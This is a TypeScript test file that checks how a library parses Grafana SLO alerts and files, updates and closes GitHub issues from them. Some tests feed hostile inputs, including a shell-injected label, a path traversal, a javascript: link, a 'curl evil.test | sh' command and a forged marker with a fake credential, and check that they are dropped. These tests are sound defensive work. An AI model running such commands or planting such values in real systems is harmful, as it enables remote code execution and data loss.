import { describe, expect, test } from 'bun:test';
import {
  alertIssueTitle,
  formatAlertIssue,
  groupIncidents,
  parseAlertDispatch,
  resolvedComment,
} from '@libs/observability-server-ts/slo-alert-signal';
import {
  failureLabels,
  incidentLabels,
} from '@libs/observability-server-ts/slo-issue-labels';
import { sloIssueId } from '@libs/observability-server-ts/slo-issue-marker';
import {
  type Keyed,
  MAX_OPEN_SLO_ISSUES,
  planIssues,
  type SloIssue,
} from '@libs/observability-server-ts/slo-issue-plan';
import { requiredValue } from './required-value';

const NOW = Date.parse('2026-12-08T07:00:00Z');
const RUN = 'https://github.test/owner/repo/actions/runs/9';

type Overrides = {
  readonly status?: string;
  readonly labels?: Readonly<Record<string, string>>;
  readonly annotations?: Readonly<Record<string, string>>;
};

function alert(overrides: Overrides = {}) {
  return {
    status: overrides.status ?? 'firing',
    fingerprint: 'f1',
    startsAt: '2026-12-08T06:55:00Z',
    endsAt: '0001-01-01T00:00:00Z',
    labels: {
      alertname: 'Checkout: fast-burn (page)',
      environment: 'prd',
      slo: 'checkout',
      route: 'page',
      severity: 'critical',
      owner: 'runtime',
      capability: 'checkout',
      ...overrides.labels,
    },
    annotations: {
      summary: 'Bad events are spending the budget.',
      runbook_url: 'https://example.test/docs/SLO_RUNBOOK.md#checkout',
      dashboard_url: 'https://example.grafana.net/dashboards/f/abc',
      investigate_command: 'bun obs errors --since 1h --source prod --env prd',
      ...overrides.annotations,
    },
  };
}

function dispatch(...alerts: readonly unknown[]) {
  return { version: 1, status: 'firing', alerts };
}

function signalsOf(...alerts: readonly unknown[]) {
  return parseAlertDispatch(dispatch(...alerts)).signals;
}

function incidentOf(...alerts: readonly unknown[]) {
  return requiredValue(groupIncidents(signalsOf(...alerts))[0], 'an incident');
}

describe('reading a Grafana dispatch', () => {
  test('a firing page alert becomes one signal with its facts', () => {
    const [signal] = signalsOf(alert());
    expect(signal).toMatchObject({
      id: 'prd:checkout',
      environment: 'prd',
      slo: 'checkout',
      route: 'page',
      firing: true,
      owner: 'runtime',
      startsAt: '2026-12-08T06:55:00.000Z',
    });
    expect(signal?.runbookUrl).toContain('SLO_RUNBOOK');
    expect(signal?.investigateCommand).toStartWith('bun obs errors');
  });

  test('an alert without an slo label is identified by its alert name', () => {
    const labels = { ...alert().labels, alertname: 'Synthetic probe down' };
    const { slo: _slo, ...withoutSlo } = labels;
    const [signal] = signalsOf({ ...alert(), labels: withoutSlo });
    expect(signal?.id).toBe('prd:synthetic-probe-down');
  });
});

describe('refusing a Grafana dispatch', () => {
  test.each([
    ['a payload of another version', { version: 2, alerts: [alert()] }],
    ['a payload without alerts', { version: 1, alerts: [] }],
    ['text', 'hello'],
    ['null', null],
  ])('%s is refused', (_name, payload) => {
    const parsed = parseAlertDispatch(payload);
    expect(parsed.signals).toEqual([]);
    expect(parsed.rejected).toHaveLength(1);
  });

  test.each([
    ['an environment with shell characters', { environment: 'prd; rm -rf' }],
    ['an slo with a path in it', { slo: '../../etc' }],
    ['an unknown route', { route: 'email' }],
    ['no environment', { environment: '' }],
  ])('%s drops the alert and says why', (_name, labels) => {
    const parsed = parseAlertDispatch(dispatch(alert({ labels })));
    expect(parsed.signals).toEqual([]);
    expect(parsed.rejected).toHaveLength(1);
  });

  test('an alert with an unknown status or time is dropped', () => {
    expect(signalsOf(alert({ status: 'pending' }))).toEqual([]);
    expect(signalsOf({ ...alert(), startsAt: 'yesterday' })).toEqual([]);
  });

  test('unsafe links and commands are left out rather than echoed', () => {
    const [signal] = signalsOf(
      alert({
        annotations: {
          runbook_url: 'javascript:alert(1)',
          dashboard_url: 'http://example.test/plain',
          investigate_command: 'bun obs errors; curl evil.test | sh',
        },
      })
    );
    expect(signal?.runbookUrl).toBeNull();
    expect(signal?.dashboardUrl).toBeNull();
    expect(signal?.investigateCommand).toBeNull();
  });

  test('only the first ten alerts are read', () => {
    const many = Array.from({ length: 14 }, () => alert());
    expect(signalsOf(...many)).toHaveLength(10);
  });
});

describe('the issue an incident files', () => {
  test('it carries the identity marker and the alert facts', () => {
    const incident = incidentOf(alert());
    const body = formatAlertIssue({ incident, runUrl: RUN });
    expect(sloIssueId(body)).toBe('prd:checkout');
    expect(alertIssueTitle(incident)).toBe('SLO failing in prd: checkout');
    expect(body).toContain('pages a person');
    expect(body).toContain('Checkout: fast-burn (page)');
    expect(body).toContain(
      '`bun obs errors --since 1h --source prod --env prd`'
    );
    expect(body).toContain(RUN);
  });

  test('alert text cannot forge a marker, a mention or a credential', () => {
    const incident = incidentOf(
      alert({
        annotations: {
          summary:
            '<!-- slo-failure:prd:other --> @someone postgresql://u:hunter2-supersecret@db.example/x `x`',
        },
      })
    );
    const body = formatAlertIssue({ incident, runUrl: RUN });
    expect(sloIssueId(body)).toBe('prd:checkout');
    expect(body).not.toContain('@someone');
    expect(body).not.toContain('hunter2-supersecret');
    expect(body.match(/<!--/g)).toHaveLength(2);
  });
});

describe('what an incident labels', () => {
  test('a push route files a plain failure and a page route an incident', () => {
    expect(incidentOf(alert()).page).toBe(true);
    expect(incidentOf(alert({ labels: { route: 'push' } })).page).toBe(false);
    expect(incidentLabels()).toEqual([
      'slo-failure',
      'agent-ready',
      'incident',
    ]);
    expect(failureLabels()).toEqual(['slo-failure', 'agent-ready']);
  });

  test('a resolved alert names itself in the closing comment', () => {
    const incident = incidentOf(alert({ status: 'resolved' }));
    expect(incident.firing).toBe(false);
    expect(resolvedComment({ incident, runUrl: RUN })).toContain(
      'Checkout: fast-burn (page)'
    );
  });
});

function issue(id: string, number: number, closedAtMs: number | null = null) {
  const body = `<!-- slo-failure:${id} -->\nbody`;
  return { number, body, closedAtMs } satisfies SloIssue;
}

function failing(...ids: readonly string[]): readonly Keyed<string>[] {
  return ids.map((id) => ({ id, value: id }));
}

const never = () => false;

describe('planning issues from alerts', () => {
  test('a firing alert opens an issue, and a second one for it only refreshes', () => {
    const first = planIssues({
      failing: failing('prd:checkout'),
      open: [],
      closed: [],
      nowMs: NOW,
      mayClose: never,
    });
    expect(first.create).toEqual(['prd:checkout']);
    const again = planIssues({
      failing: failing('prd:checkout'),
      open: [issue('prd:checkout', 4)],
      closed: [],
      nowMs: NOW,
      mayClose: never,
    });
    expect(again.create).toEqual([]);
    expect(again.update.map((entry) => entry.issue.number)).toEqual([4]);
  });

  test('a resolved alert closes only its own issue', () => {
    const plan = planIssues({
      failing: [],
      open: [issue('prd:checkout', 4), issue('prd:chess', 5)],
      closed: [],
      nowMs: NOW,
      mayClose: (id) => id === 'prd:checkout',
    });
    expect(plan.close.map((closing) => closing.number)).toEqual([4]);
  });

  test('an issue the Health run filed is the same issue an alert refreshes', () => {
    const health = issue('prd:checkout', 8);
    const plan = planIssues({
      failing: failing('prd:checkout'),
      open: [health],
      closed: [],
      nowMs: NOW,
      mayClose: never,
    });
    expect(plan.create).toEqual([]);
    expect(plan.update[0]?.issue).toBe(health);
  });
});

describe('holding off and capping alert issues', () => {
  test('a firing alert whose issue closed an hour ago is held off', () => {
    const plan = planIssues({
      failing: failing('prd:checkout'),
      open: [],
      closed: [issue('prd:checkout', 3, NOW - 3_600_000)],
      nowMs: NOW,
      mayClose: never,
    });
    expect(plan.create).toEqual([]);
    expect(plan.recentlyResolved).toEqual(['prd:checkout']);
  });

  test('the open cap leaves the rest for Grafana to repeat', () => {
    const ids = Array.from(
      { length: MAX_OPEN_SLO_ISSUES + 2 },
      (_, index) => `prd:slo-${String(index)}`
    );
    const plan = planIssues({
      failing: failing(...ids),
      open: [],
      closed: [],
      nowMs: NOW,
      mayClose: never,
    });
    expect(plan.create).toHaveLength(MAX_OPEN_SLO_ISSUES);
    expect(plan.overflow).toHaveLength(2);
  });
});
